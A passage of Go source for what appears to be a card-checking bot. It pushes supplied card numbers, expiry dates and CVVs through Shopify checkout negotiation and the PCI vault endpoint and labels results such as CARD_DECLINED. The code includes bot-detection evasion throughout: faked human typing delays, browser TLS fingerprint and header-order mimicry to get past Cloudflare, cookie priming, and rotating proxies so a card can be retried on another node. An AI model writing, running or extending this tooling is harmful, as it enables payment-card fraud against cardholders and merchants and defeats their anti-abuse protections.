			if ms, cerr := strconv.Atoi(strings.TrimSpace(s)); cerr == nil && ms > 0 {
				d = time.Duration(ms) * time.Millisecond
			}
		}
		if d < pollMinDelay {
			d = pollMinDelay
		}
		if d > pollMaxDelay {
			d = pollMaxDelay
		}
		return d
	}

	// - Proposal stage: shipping proposal + delivery proposal -
	// The negotiation stage can reject a proposal with a fixable error
	// (postal format, zone coverage, phone pattern or a presentment
	// currency the shop does not accept). The fix is applied and the
	// proposal re-issued, at most 3 attempts in total. A run without
	// negotiation errors issues exactly the same requests as before.

	// Human gap: time for the checkout-web JS bundle to load and render
	// before the first negotiate/Proposal call fires.
	opsSleepCtx(ctx, time.Duration(150+rand.Intn(350))*time.Millisecond)

	// Safety net for the reduced first proposal: a seller may answer it with
	// an address/delivery negotiation code, or with no rate strategy at all,
	// both of which a full identity never triggers. One extra attempt is held
	// back for exactly that case, so the A/B can never turn a store into a
	// false negative.
	proposalAttemptsAllowed := negotiationMaxProposalAttempts
	identityFallbackDone := false
	offerFullIdentity := func(attempt int) bool {
		if !firstProposalMinimal || identityFallbackDone || attempt > 0 {
			return false
		}
		identityFallbackDone = true
		proposalAttemptsAllowed++
		log.Printf("[proposal] reduced first Proposal rejected - retrying once with the full identity")
		return true
	}

	for proposalAttempt := 0; proposalAttempt < proposalAttemptsAllowed; proposalAttempt++ {
		// No new proposal on a spent budget.
		if ctx.Err() != nil {
			return opsAbortResult(ctx, gateway, totalPrice, currency)
		}
		// Snapshot the shape this attempt is about to send: revealProposalIdentity
		// runs right after the response, so the flag cannot be read later.
		attemptUsedReducedIdentity := proposalAddressIsReduced()
		for i := 0; i < 2; i++ {
			_, respText, err = doGQLRequest(ctx, client, gqlURL, map[string]string{"operationName": "Proposal"}, gqlHeaders, proposalBody)
			trace.set("proposal", respText)
			if err != nil {
				if ctx.Err() != nil {
					return opsAbortResult(ctx, gateway, totalPrice, currency)
				}
				if i == 1 {
					return CheckResult{Success: false, Response: "Proposal request failed: " + err.Error(), Gateway: gateway, Price: totalPrice, Currency: currency}
				}
				if !opsSleepCtx(ctx, 300*time.Millisecond) {
					return opsAbortResult(ctx, gateway, totalPrice, currency)
				}
				continue
			}
			trimmed := strings.TrimSpace(respText)
			if trimmed != "" && !strings.HasPrefix(strings.ToLower(trimmed[:min(15, len(trimmed))]), "<") {
				break
			}
			if i == 0 {
				opsSleepCtx(ctx, 300*time.Millisecond)
			}
		}

		// The first Proposal has now been sent in the cold-session shape.
		// Everything after it (a negotiation retry, the delivery Proposal, the
		// submit) carries the full identity - that is the order a shopper
		// fills the form in, and keeping the first call identity-free is what
		// the risk model expects from a genuine first quote.
		revealProposalIdentity()

		if isCaptchaRequired(respText) {
			// The bot check fired: no bank was ever contacted, so this must not
			// read as a card verdict. The bot code travels on Code (classify.go
			// buckets it as an error, the display is masked to "ERROR").
			return CheckResult{Success: false, Response: "CAPTCHA_REQUIRED", Code: "CAPTCHA_REQUIRED", Gateway: gateway, Price: totalPrice, Currency: currency}
		}
		if respText == "" {
			return CheckResult{Success: false, Response: "Empty response (Proposal shipping)", Gateway: gateway, Price: totalPrice, Currency: currency}
		}

		var propResp map[string]interface{}
		if err := json.Unmarshal([]byte(respText), &propResp); err != nil {
			return CheckResult{Success: false, Response: "Invalid JSON from Proposal: " + err.Error(), Gateway: gateway, Price: totalPrice, Currency: currency}
		}
		if errs, ok := propResp["errors"]; ok {
			errList, _ := errs.([]interface{})
			msgs := make([]string, 0)
			for _, e := range errList {
				if em, ok := e.(map[string]interface{}); ok {
					msgs = append(msgs, fmt.Sprintf("%v", em["message"]))
				}
			}
			return CheckResult{Success: false, Response: "GraphQL Error: " + strings.Join(msgs, "; "), Gateway: gateway, Price: totalPrice, Currency: currency}
		}

		// - Negotiation errors of the shipping proposal -
		// The negotiation stage answers with a machine readable error instead
		// of a proposal. A bot block and the two dead ends (no delivery
		// strategy / out of stock) end the run, every other known error is
		// repaired and the proposal re-issued. A term the seller is still
		// computing, a moved total and a changed delivery line are re-proposed
		// as well: none of them is a verdict.
		negErrs := collectNegotiationErrors(respText)
		if ne, hasNegErr := negotiationFirstAction(negErrs); hasNegErr {
			switch ne.Action {
			case actBot:
				return CheckResult{Success: false, Response: "CAPTCHA_REQUIRED", Code: ne.Code, Gateway: gateway, Price: totalPrice, Currency: currency}
			case actNoDelivery:
				return CheckResult{Success: false, Response: ne.Code, Code: ne.Code, Gateway: gateway, Price: totalPrice, Currency: currency}
			case actStockOut:
				return CheckResult{Success: false, Response: ne.Code, Code: ne.Code, Gateway: gateway, Price: totalPrice, Currency: currency}
			}
			if retry, _ := negotiationRetryDecision(negErrs); retry {
				// The attempt budget is spent, or no bounded fix exists (e.g.
				// the shop listed no presentment currency left to try): surface
				// the raw negotiation code, which is the real evidence, instead
				// of parsing a body that carries no proposal.
				if proposalAttempt+1 >= negotiationMaxProposalAttempts || !applyNegotiationFix(ne) {
					if offerFullIdentity(proposalAttempt) {
						continue
					}
					return CheckResult{Success: false, Response: ne.Code, Code: ne.Code, Gateway: gateway, Price: totalPrice, Currency: currency}
				}
				continue
			}
		}
		if rec, recCode := negotiationRecoverable(negErrs); rec != neRecoverNone {
			// Wait and re-propose while the budgets pay for it.
			if proposalAttempt+1 < negotiationMaxProposalAttempts && prepareRecoverableNegotiation(rec, respText) {
				continue
			}
			// The card budget ended while waiting: no negotiation code is a
			// verdict, so the run ends as an abort.
			if ctx.Err() != nil {
				return opsAbortResult(ctx, gateway, totalPrice, currency)
			}
			// Out of attempts or out of wait budget. Like the Python reference
			// (shp.py 5656-5694) the run then continues with the freshest
			// values when this response still carries a proposal - the submit
			// stage has its own pending-terms recovery - and only a response
			// without one is surfaced, by its raw code.
			if navMap(propResp, "data", "session", "negotiate", "result", "sellerProposal") == nil {
				if offerFullIdentity(proposalAttempt) {
					continue
				}
				return CheckResult{Success: false, Response: recCode, Code: recCode, Gateway: gateway, Price: totalPrice, Currency: currency}
			}
		}

		// Parse result
		data := navMap(propResp, "data", "session", "negotiate")
		if data == nil {
			return CheckResult{Success: false, Response: "No negotiate in response", Gateway: gateway, Price: totalPrice, Currency: currency}
		}
		result := navMap(data, "result")
		if result == nil {
			return CheckResult{Success: false, Response: "No result in negotiate", Gateway: gateway, Price: totalPrice, Currency: currency}
		}
		resultType := fmt.Sprintf("%v", result["__typename"])
		switch resultType {
		case "CheckpointDenied":
			return CheckResult{Success: false, Response: "CARD_DECLINED", Code: "CHECKPOINT_REQUIRED", Gateway: gateway, Price: totalPrice, Currency: currency}
		case "Throttled":
			// Rate limited, not a verdict. Shopify hands back its own hint
			// (pollAfter / queueToken): adopt the token and wait the hinted
			// time, then re-propose while the attempt and wait budgets allow.
			// When they are spent the throttle is surfaced with its code, so
			// the site is retried later instead of the card being written off.
			if newQT := rawCodeValue(fmt.Sprintf("%v", result["queueToken"])); newQT != "" {
				queueToken = newQT
				proposalVars["queueToken"] = queueToken
			}
			if proposalAttempt+1 < negotiationMaxProposalAttempts &&
				negotiationWait(negotiationThrottleDelay(result)) {
				continue
			}
			if ctx.Err() != nil {
				return opsAbortResult(ctx, gateway, totalPrice, currency)
			}
			return CheckResult{Success: false, Response: "Throttled", Code: "THROTTLED", Gateway: gateway, Price: totalPrice, Currency: currency}
		case "NegotiationResultFailed":
			return CheckResult{Success: false, Response: "Negotiation failed", Gateway: gateway, Price: totalPrice, Currency: currency}
		}

		if newQT := fmt.Sprintf("%v", result["queueToken"]); newQT != "" && newQT != "<nil>" {
			queueToken = newQT
			proposalVars["queueToken"] = queueToken
		}

		// Extract checkpointData - api.py: checkpoint_data = result.get('checkpointData')
		// Shopify returns this on some stores; must be forwarded in submit input.
		checkpointData = ""
		if cd := fmt.Sprintf("%v", result["checkpointData"]); cd != "" && cd != "<nil>" {
			checkpointData = cd
		}

		sellerProp = navMap(result, "sellerProposal")
		if sellerProp == nil {
			return CheckResult{Success: false, Response: "Seller proposal null", Gateway: gateway, Price: totalPrice, Currency: currency}
		}
		if tfv := fmt.Sprintf("%v", sellerProp["transformerFingerprintV2"]); tfv != "" && tfv != "<nil>" {
			proposalVars["transformerFingerprintV2"] = tfv
		}

		// The seller's tax-inclusive status can differ from what the
		// checkout page showed (the flag depends on the zone), so it is
		// kept in sync with every response.
		if v, found := geoExSellerTaxesIncluded(respText); found && v != taxesIncluded {
			taxesIncluded = v
			if taxes, ok := proposalVars["taxes"].(map[string]interface{}); ok {
				negotiationSetTaxes(taxes, taxAmount, currency, taxesIncluded)
			}
		}

		// - Country detection from the proposal response -
		// The store may negotiate in another country than the HTML currency
		// suggested. When the derived country differs from the country the
		// address was built for, the address is re-picked for it and the buyer
		// identity is rebuilt before the next proposal.
		if cc3 := resolveCountryFromResponse(respText, currency); cc3 != "" && cc3 != addr.CountryCode {
			addr = pickAddrByCountry(cc3)
			applyProposalIdentity()
		}

		paymentLines := navSlice(sellerProp, "payment", "availablePaymentLines")
		isNonCardGateway := func(name, id string) bool {
			chk := strings.ToLower(name + " " + id)
			for _, kw := range []string{
				"paypal", "google_pay", "googlepay", "shop_pay", "shoppay", "shop pay",
				"shopify_installments", "klarna", "afterpay", "afterpay_clearpay", "clearpay",
				"sezzle", "affirm", "zip", "laybuy", "amazon_pay", "amazon pay",
				"apple_pay", "applepay",
			} {
				if strings.Contains(chk, kw) {
					return true
				}
			}
			return false
		}
		fallbackPayID, fallbackGW := "", ""
		for _, pl := range paymentLines {
			pm := navMap(pl, "paymentMethod")
			if pm == nil {
				continue
			}
			id := fmt.Sprintf("%v", pm["paymentMethodIdentifier"])
			name := fmt.Sprintf("%v", pm["name"])
			disp := fmt.Sprintf("%v", pm["extensibilityDisplayName"])
			if disp == "<nil>" || disp == "" {
				disp = name
			}
			if id == "" || id == "<nil>" {
				continue
			}
			if isNonCardGateway(disp, id) {
				// store as fallback in case no direct-card method exists
				if fallbackPayID == "" {
					fallbackPayID = id
					if disp != "" && disp != "<nil>" {
						fallbackGW = disp
					} else if name != "" && name != "<nil>" {
						fallbackGW = name
					}
				}
				continue
			}
			paymentIdentifier = id
			if disp != "" && disp != "<nil>" {
				gateway = disp
			} else if name != "" && name != "<nil>" {
				gateway = name
			}
			break
		}
		if paymentIdentifier == "" && fallbackPayID != "" {
			paymentIdentifier = fallbackPayID
			gateway = fallbackGW
		}
		if paymentIdentifier == "" {
			// No usable payment method. A store that exposes no payment
			// method identifier at all (no Shopify Payments line in the
			// proposal and nothing in the checkout HTML) can never be
			// processed - a deterministic dead end, so the site is evicted
			// instead of retried forever. A gateway that WAS found but is
			// unusable keeps the old message.
			htmlGateway := geoExGateway(text)
			htmlNoIdentifier := htmlGateway == "" || negotiationHTMLPaymentMethodID(text) == ""
			if htmlNoIdentifier && !negotiationHasShopifyPayments(sellerProp) {
				return CheckResult{Success: false, Response: "UNSUPPORTED_GATEWAY", Code: "UNSUPPORTED_GATEWAY", Gateway: gateway, Price: totalPrice, Currency: currency}
			}
			return CheckResult{Success: false, Response: "No payment method available", Gateway: gateway, Price: totalPrice, Currency: currency}
		}

		// Extract delivery + tax + shipping amounts
		runningTotal = "0.00"
		if rt := navMap(sellerProp, "runningTotal", "value"); rt != nil {
			runningTotal = fmt.Sprintf("%v", rt["amount"])
		}
		// Echo the seller's combined tax+duty total, exactly like submit.go:
		// tax.totalTaxAndDutyAmount, then duty.totalTaxAndDutyAmount, then the
		// pure tax.totalTaxAmount. A pure totalTaxAmount is short by the duty
		// on international / GlobalE stores, so the seller answers the
		// proposal-delivery step with PAYMENTS_UNACCEPTABLE_PAYMENT_AMOUNT.
		// submitSellerTaxAmount returns "" while a tax or duty term is still
		// PendingTerms, so a half-computed total never replaces the last
		// settled one (taxAmount keeps its previous value then).
		if v := submitSellerTaxAmount(respText); v != "" {
			taxAmount = v
		}
		shippingAmount = "0"
		deliveryStrategy = ""
		if dlLines := navSlice(sellerProp, "delivery", "deliveryLines"); len(dlLines) > 0 {
			dlLine := navMap(dlLines[0])
			if dlLine != nil {
				strategies := navSlice(dlLine, "availableDeliveryStrategies")
				if len(strategies) > 0 {
					strat := navMap(strategies[0])
					if strat != nil {
						deliveryStrategy = fmt.Sprintf("%v", strat["handle"])
						if amt := navMap(strat, "amount", "value"); amt != nil {
							shippingAmount = fmt.Sprintf("%v", amt["amount"])
						}
					}
				}
			}
		}
		// Keep the best shipping amount across the proposal attempts: an
		// error response carries no delivery lines at all, and the
		// amount the store quoted earlier is still the valid one.
		if f, ferr := strconv.ParseFloat(shippingAmount, 64); ferr == nil && f > 0 {
			if bf, berr := strconv.ParseFloat(bestShipping, 64); berr != nil || bf < f {
				bestShipping = shippingAmount
			}
		} else if bestShipping != "" {
			shippingAmount = bestShipping
		}

		// Compute the real total price the same way Python does:
		// total_price = str(float(running_total) + shipping_amount + tax_amount)
		if rt, err2 := strconv.ParseFloat(runningTotal, 64); err2 == nil {
			ship, _ := strconv.ParseFloat(shippingAmount, 64)
			tax, _ := strconv.ParseFloat(taxAmount, 64)
			totalPrice = fmt.Sprintf("%.2f", rt+ship+tax)
		}

		// A rate quote that came back without a strategy is the one case where
		// the withheld street address costs us the handle the delivery
		// proposal needs. Re-quote once with the full identity instead of
		// sending a delivery line with an empty handle.
		if deliveryStrategy == "" && requiresShipping && attemptUsedReducedIdentity && offerFullIdentity(proposalAttempt) {
			continue
		}

		deliveryVars := deepCopyMap(proposalVars)
		if !requiresShipping {
			deliveryVars["delivery"] = map[string]interface{}{
				"deliveryLines": []interface{}{map[string]interface{}{
					"selectedDeliveryStrategy": map[string]interface{}{
						"deliveryStrategyMatchingConditions": map[string]interface{}{
							"estimatedTimeInTransit": map[string]interface{}{"any": true},
							"shipments":              map[string]interface{}{"any": true},
						},
						"options": map[string]interface{}{},
					},
					"targetMerchandiseLines": map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": stableID}}},
					"deliveryMethodTypes":    []string{"NONE"},
					"expectedTotalPrice":     map[string]interface{}{"any": true},
					"destinationChanged":     true,
				}},
				"noDeliveryRequired":            []interface{}{},
				"useProgressiveRates":           false,
				"prefetchShippingRatesStrategy": nil,
				"supportsSplitShipping":         true,
			}
		} else {
			if dl, ok := deliveryVars["delivery"].(map[string]interface{}); ok {
				if dlLines, ok := dl["deliveryLines"].([]interface{}); ok && len(dlLines) > 0 {
					if dlLine, ok := dlLines[0].(map[string]interface{}); ok {
						dlLine["selectedDeliveryStrategy"] = map[string]interface{}{
							"deliveryStrategyByHandle": map[string]interface{}{
								"handle":             deliveryStrategy,
								"customDeliveryRate": false,
							},
							"options": map[string]interface{}{},
						}
						dlLine["targetMerchandiseLines"] = map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": stableID}}}
						dlLine["expectedTotalPrice"] = map[string]interface{}{"value": map[string]interface{}{"amount": shippingAmount, "currencyCode": currency}}
						dlLine["destinationChanged"] = false
					}
				}
			}
		}
		deliveryVars["payment"].(map[string]interface{})["billingAddress"] = map[string]interface{}{
			"streetAddress": map[string]interface{}{
				"address1": addr.Address1, "address2": "", "city": addr.City,
				"countryCode": addr.CountryCode, "postalCode": addr.PostalCode,
				"firstName": firstName, "lastName": lastName,
				"zoneCode": addr.ZoneCode, "phone": addr.Phone,
			},
		}
		if taxes, ok := deliveryVars["taxes"].(map[string]interface{}); ok {
			negotiationSetTaxes(taxes, taxAmount, currency, taxesIncluded)
		}

		// Human gap: time to pick a shipping option before the delivery
		// proposal is sent.
		opsSleepCtx(ctx, time.Duration(100+rand.Intn(200))*time.Millisecond)
		if ctx.Err() != nil {
			return opsAbortResult(ctx, gateway, totalPrice, currency)
		}

		deliveryBody := map[string]interface{}{
			"query":         queryProposalDelivery,
			"variables":     deliveryVars,
			"operationName": "Proposal",
		}
		_, delivRespText, _ = doGQLRequest(ctx, client, gqlURL, map[string]string{"operationName": "Proposal"}, gqlHeaders, deliveryBody)
		trace.set("delivery", delivRespText)
		if ctx.Err() != nil {
			return opsAbortResult(ctx, gateway, totalPrice, currency)
		}
		if delivRespText != "" {
			var d2 map[string]interface{}
			if json.Unmarshal([]byte(delivRespText), &d2) == nil {
				r2 := navMap(d2, "data", "session", "negotiate", "result")
				if r2 != nil {
					if newQT := fmt.Sprintf("%v", r2["queueToken"]); newQT != "" && newQT != "<nil>" {
						queueToken = newQT
						proposalVars["queueToken"] = queueToken
						deliveryVars["queueToken"] = queueToken
					}
					sp2 := navMap(r2, "sellerProposal")
					if sp2 != nil {
						if tfv := fmt.Sprintf("%v", sp2["transformerFingerprintV2"]); tfv != "" && tfv != "<nil>" {
							deliveryVars["transformerFingerprintV2"] = tfv
							proposalVars["transformerFingerprintV2"] = tfv
						}
					}
				}
			}
			// - Refresh session token from delivery response -
			if newSST := extractBetween(delivRespText, `"sessionToken":"`, `"`); newSST != "" {
				sst = newSST
				gqlHeaders["x-checkout-one-session-token"] = sst
			}
			// - Delivery handle regex fallbacks from raw response text -
			if deliveryStrategy == "" {
				// Pattern 1: selectedDeliveryStrategy with CompleteDeliveryStrategy typename
				if m := regexp.MustCompile(`"selectedDeliveryStrategy"\s*:\s*\{"handle"\s*:\s*"([^"]+)"\s*,\s*"__typename"\s*:\s*"CompleteDeliveryStrategy"`).FindStringSubmatch(delivRespText); len(m) > 1 {
					deliveryStrategy = m[1]
				}
			}
			if deliveryStrategy == "" {
				// Pattern 2: UUID-style handle (32hex-32hex)
				if m := regexp.MustCompile(`"handle"\s*:\s*"([a-f0-9]{32}-[a-f0-9]{32})"`).FindStringSubmatch(delivRespText); len(m) > 1 {
					deliveryStrategy = m[1]
				}
			}
			if deliveryStrategy == "" {
				// Pattern 3: signedHandle fallback
				if m := regexp.MustCompile(`"signedHandle"\s*:\s*"([^"]+)"`).FindStringSubmatch(delivRespText); len(m) > 1 {
					deliveryStrategy = m[1]
				}
			}
		}

		// - Negotiation errors of the delivery proposal -
		// Same handling as for the shipping proposal: a bot block and the two
		// dead ends end the run, a fixable error is repaired and the proposal
		// re-issued. A pending term, a moved total and a changed delivery line
		// are re-proposed as well - the stale handle is dropped first.
		if delivErrs := collectNegotiationErrors(delivRespText); len(delivErrs) > 0 {
			if ne, hasNegErr := negotiationFirstAction(delivErrs); hasNegErr {
				switch ne.Action {
				case actBot:
					return CheckResult{Success: false, Response: "CAPTCHA_REQUIRED", Code: ne.Code, Gateway: gateway, Price: totalPrice, Currency: currency}
				case actNoDelivery:
					return CheckResult{Success: false, Response: ne.Code, Code: ne.Code, Gateway: gateway, Price: totalPrice, Currency: currency}
				case actStockOut:
					return CheckResult{Success: false, Response: ne.Code, Code: ne.Code, Gateway: gateway, Price: totalPrice, Currency: currency}
				}
				if retry, _ := negotiationRetryDecision(delivErrs); retry {
					if proposalAttempt+1 >= negotiationMaxProposalAttempts || !applyNegotiationFix(ne) {
						return CheckResult{Success: false, Response: ne.Code, Code: ne.Code, Gateway: gateway, Price: totalPrice, Currency: currency}
					}
					continue
				}
			}
			if rec, _ := negotiationRecoverable(delivErrs); rec != neRecoverNone {
				// Same rule as for the shipping proposal: re-propose while the
				// budgets pay for it, otherwise continue with what we have (the
				// submit stage decides on a still-unsettled term).
				if proposalAttempt+1 < negotiationMaxProposalAttempts && prepareRecoverableNegotiation(rec, delivRespText) {
					continue
				}
			}
		}
		break
	}
	// - end proposal retry loop -

	monthInt, _ := strconv.Atoi(mes)
	yearInt, _ := strconv.Atoi(ano)
	// - payment_session_scope: use vault domain from HTML if available -
	pciScope := vaultDomain
	if pciScope == "" {
		pciScope = parseHostname(ourl)
	}
	// - vault endpoint: use extracted URL if available -
	pciEndpoint := vaultURL
	if pciEndpoint == "" {
		pciEndpoint = "https://checkout.pci.shopifyinc.com/sessions"
	}
	// - pci host for origin/referer headers -
	pciHost := "checkout.pci.shopifyinc.com"
	if pu, perr := url.Parse(pciEndpoint); perr == nil && pu.Host != "" {
		pciHost = pu.Host
	}

	vaultPayload := map[string]interface{}{
		"credit_card": map[string]interface{}{
			"number":             cc,
			"month":              monthInt,
			"year":               yearInt,
			"verification_value": cvv,
			"start_month":        nil,
			"start_year":         nil,
			"issue_number":       "",
			"name":               firstName + " " + lastName,
		},
		"payment_session_scope": pciScope,
	}
	vaultPayloadBytes, _ := json.Marshal(vaultPayload)
	// Build the vault referer using the extracted build ID if available, else a recent fallback
	vaultBuildID := buildID
	if vaultBuildID == "" {
		vaultBuildID = "a8e4a94"
	}
	vaultReferer := "https://" + pciHost + "/build/" + vaultBuildID + "/number-ltr.html?identifier=&locationURL="

	vaultHeaders := map[string]string{
		"content-type":             "application/json",
		"accept":                   "application/json",
		"accept-language":          acceptLang,
		"origin":                   "https://" + pciHost,
		"referer":                  vaultReferer,
		"user-agent":               ua.UA,
		"sec-fetch-dest":           "empty",
		"sec-fetch-mode":           "cors",
		"sec-fetch-site":           "same-origin",
		"sec-fetch-storage-access": "active",
	}
	if ua.ChUA != "" {
		vaultHeaders["sec-ch-ua"] = ua.ChUA
		vaultHeaders["sec-ch-ua-mobile"] = ua.ChMobile
		vaultHeaders["sec-ch-ua-platform"] = ua.ChPlatform
	}
	applyUAHeadersMap(vaultHeaders, ua)
	if identSig != "" {
		vaultHeaders["shopify-identification-signature"] = identSig
		vaultHeaders["x-checkout-cardsink-caller-identification-signature"] = identSig
	}

	// The PCI vault sits behind Cloudflare, so it has to see the SAME TLS/HTTP
	// fingerprint as the rest of the flow. A plain net/http client presents
	// Go's crypto/tls ClientHello, which CF scores as a non-browser and answers
	// with 403/429. Cookie jar is still REQUIRED (the CF preflight GET sets
	// _cf_bm/_cfuvid that the POST must carry) and it stays separate from the
	// main jar because __cf_bm is bound to the egress IP and User-Agent.
	vaultJar := newCookieJar()
	// Keep the whole vault step inside a small slice of the card deadline.
	// A 20s tls-client timeout per attempt turned a bad/slow proxy into a
	// 25s card 504; one short proxy attempt followed by one short direct
	// attempt fits the Heroku deadline and still covers a dead proxy.
	vaultProxyURL := proxyURL
	if proxyBad(proxyURL) {
		log.Printf("[VAULT] proxy in cooldown - skipping it and using DIRECT site=%s", parseHostname(ourl))
		vaultProxyURL = ""
	}
	vaultProxyTimeout := 4
	if vaultProxyURL == "" {
		vaultProxyTimeout = 6
	}
	vaultClient, vaultClientErr := newTLSClientJarTimeout(vaultProxyURL, ua.TLS, vaultJar, vaultProxyTimeout)
	if vaultClientErr != nil && vaultProxyURL != "" {
		vaultClient, vaultClientErr = newFallbackClient(ua.TLS, vaultJar, 20)
	}
	if vaultClientErr != nil {
		log.Printf("[VAULT] client build failed: %v", vaultClientErr)
		return CheckResult{Success: false, Response: "Vault: TLS client error: " + vaultClientErr.Error(), Gateway: gateway, Price: totalPrice, Currency: currency}
	}

	// primeVaultCF loads card_fields.js through the same client that will POST
	// to /sessions, so Cloudflare issues its bot-management cookies on that
	// exact TLS session. Real browsers always load this JS before posting;
	// without it CF sees a cold POST and returns 403/429.
	primeVaultCF := func(c browserClient, label string) {
		cfReq, cfErr := fhttp.NewRequest("GET", "https://"+pciHost+"/dist/card_fields.js", nil)
		if cfErr != nil {
			return
		}
		cfReq.Header = fhttp.Header{
			"accept":             []string{"*/*"},
			"accept-language":    []string{acceptLang},
			"referer":            []string{ourl},
			"sec-fetch-dest":     []string{"script"},
			"sec-fetch-mode":     []string{"no-cors"},
			"sec-fetch-site":     []string{"cross-site"},
			fhttp.HeaderOrderKey: orderXHR,
		}
		applyUA(cfReq.Header, ua)
		// The preflight is a warm-up, not a hard dependency: cap it at 2s so
		// a dead proxy cannot eat the vault budget before the POST is tried.
		cfCtx, cancel := context.WithTimeout(ctx, 1500*time.Millisecond)
		cfReq = cfReq.WithContext(cfCtx)
		cfResp, cfRErr := c.Do(cfReq)
		cancel()
		if cfRErr == nil {
			log.Printf("[VAULT] %s preflight GET card_fields.js -> %d", label, cfResp.StatusCode)
			io.Copy(io.Discard, cfResp.Body)
			cfResp.Body.Close()
		} else {
			log.Printf("[VAULT] %s preflight GET card_fields.js FAILED: %v", label, cfRErr)
		}
	}

	// - DEBUG: log vault pre-conditions -
	log.Printf("[VAULT] site=%s endpoint=%s scope=%s identSig=%v vaultURL_from_html=%v vaultDomain_from_html=%v",
		parseHostname(ourl), pciEndpoint, pciScope,
		identSig != "", vaultURL != "", vaultDomain != "")

	vaultLabel := "proxy"
	if vaultProxyURL == "" {
		vaultLabel = "direct"
	}
	primeVaultCF(vaultClient, vaultLabel)

	// - extractVaultToken: try all known field names (matching Python ex_pci_fields) -
	extractVaultToken := func(body []byte) string {
		var td map[string]interface{}
		if json.Unmarshal(body, &td) == nil {
			for _, key := range []string{"id", "token", "payment_token", "payment_session_id", "session_id"} {
				if v := fmt.Sprintf("%v", td[key]); v != "" && v != "<nil>" && v != "null" {
					return v
				}
			}
			// nested data.id
			if dataMap, ok := td["data"].(map[string]interface{}); ok {
				if v := fmt.Sprintf("%v", dataMap["id"]); v != "" && v != "<nil>" && v != "null" {
					return v
				}
			}
		}
		// Regex fallback - ONLY for malformed/partial JSON that failed to parse
		for _, pat := range []string{
			`"id"\s*:\s*"([^"]+)"`,
			`"token"\s*:\s*"([^"]+)"`,
			`"payment_session_id"\s*:\s*"([^"]+)"`,
			`"session_id"\s*:\s*"([^"]+)"`,
		} {
			if m := regexp.MustCompile(pat).FindSubmatch(body); len(m) > 1 {
				return string(m[1])
			}
		}
		return ""
	}

	vaultAttempt := 0
	doVault := func() (string, error) {
		vaultAttempt++
		// - PCI semaphore: cap concurrent vault calls to avoid CF 429 burst -
		// Waiting for a slot is part of the card budget: a cancelled card
		// must not sit here behind other cards.
		select {
		case pciSemaphore <- struct{}{}:
		case <-ctx.Done():
			return "", ctx.Err()
		}
		defer func() { <-pciSemaphore }()

		req, _ := fhttp.NewRequest("POST", pciEndpoint, bytes.NewReader(vaultPayloadBytes))
		req.Header = fhttp.Header{fhttp.HeaderOrderKey: orderXHR}
		headerOrder := []string{
			"content-type", "accept", "accept-language",
			"sec-ch-ua", "sec-ch-ua-mobile", "sec-ch-ua-platform",
			"origin", "referer", "user-agent",
			"sec-fetch-dest", "sec-fetch-mode", "sec-fetch-site", "sec-fetch-storage-access",
			"shopify-identification-signature", "x-checkout-cardsink-caller-identification-signature",
		}
		for _, k := range headerOrder {
			if v, ok := vaultHeaders[k]; ok {
				req.Header[k] = []string{v}
			}
		}
		req = req.WithContext(ctx)
		resp, err := vaultClient.Do(req)
		if err != nil {
			// A card-budget abort is not a vault/vault-proxy fault: never
			// classify it (the caller unwinds on ctx.Err()).
			if ctx.Err() != nil {
				return "", ctx.Err()
			}
			errStr := err.Error()
			// Classify error for easier debugging
			errKind := "CONN_ERR"
			if strings.Contains(errStr, "Payment Required") || strings.Contains(errStr, "402") {
				errKind = "PROXY_402_EXHAUSTED"
			} else if strings.Contains(errStr, "Authentication Required") || strings.Contains(errStr, "407") {
				errKind = "PROXY_AUTH_FAIL"
			} else if strings.Contains(errStr, "timeout") || strings.Contains(errStr, "i/o timeout") {
				errKind = "TIMEOUT"
			} else if strings.Contains(errStr, "connection refused") {
				errKind = "CONN_REFUSED"
			} else if strings.Contains(errStr, "no such host") {
				errKind = "DNS_FAIL"
			} else if strings.Contains(errStr, "proxyconnect") {
				errKind = "PROXY_CONNECT_FAIL"
			}
			log.Printf("[VAULT] attempt=%d kind=%s POST error: %v", vaultAttempt, errKind, err)
			return "", fmt.Errorf("%s: %s", errKind, errStr)
		}
		defer resp.Body.Close()
		body, _ := io.ReadAll(resp.Body)
		preview := string(body)
		if len(preview) > 500 {
			preview = preview[:500]
		}
		log.Printf("[VAULT] attempt=%d status=%d body=%s", vaultAttempt, resp.StatusCode, preview)
		// 429 = rate-limited; 403 = CF blocking; both logged differently
		if resp.StatusCode == 429 {
			return "", fmt.Errorf("RATE_LIMITED_429 body=%s", preview)
		}
		if resp.StatusCode == 403 {
			return "", fmt.Errorf("CF_403_FORBIDDEN body=%s", preview)
		}
		id := extractVaultToken(body)
		if id == "" {
			return "", fmt.Errorf("NO_TOKEN status=%d body=%s", resp.StatusCode, preview)
		}
		return id, nil
	}

	// Retry up to 3 times with backoff for all error types
	token := ""
	var vaultErr error
	proxyMasked := ""
	if proxyURL != "" {
		// Mask credentials for logging: http://user:pass@host:port - http://***@host:port
		if atIdx := strings.LastIndex(proxyURL, "@"); atIdx > 0 {
			proxyMasked = "http://***@" + proxyURL[atIdx+1:]
		} else {
			proxyMasked = proxyURL
		}
	}
	log.Printf("[VAULT] start site=%s proxy=%q scope=%s", parseHostname(ourl), proxyMasked, pciScope)

	// No vault stage on a spent budget.
	if ctx.Err() != nil {
		return opsAbortResult(ctx, gateway, totalPrice, currency)
	}

	// Human gap: time spent typing the card number/expiry/CVC before the
	// vault tokenize call fires.
	opsSleepCtx(ctx, time.Duration(200+rand.Intn(300))*time.Millisecond)

	// One proxy attempt only: 402/407 are permanent for this proxy, and a
	// timeout retry just burns the card deadline. The bot retries the card on
	// another node/proxy when it sees a fast vault failure.
	for attempt := 0; attempt < 1; attempt++ {
		token, vaultErr = doVault()
		if token != "" {
			break
		}
		if ctx.Err() != nil {
			return opsAbortResult(ctx, gateway, totalPrice, currency)
		}
		if vaultErr != nil {
			log.Printf("[VAULT] proxy_attempt=%d failed err=%v", attempt+1, vaultErr)
			es := strings.ToUpper(vaultErr.Error())
			if strings.Contains(es, "PROXY_") || strings.Contains(es, "TIMEOUT") || strings.Contains(es, "CONN_ERR") {
				markProxyBadIfFault(proxyURL, vaultErr)
			}
		}
	}

	// Direct fallback: trigger on ANY failure - connection errors, proxy 402, CF 403, NO_TOKEN.
	// VPS IP can reach checkout.pci.shopifyinc.com directly (confirmed: 200 without proxy).
	// Do NOT skip on CF_403 - CF may allow VPS IP on a different route than the proxy IP.
	if token == "" && vaultErr != nil {
		// A cancelled card gets no direct fallback: the budget is gone.
		if ctx.Err() != nil {
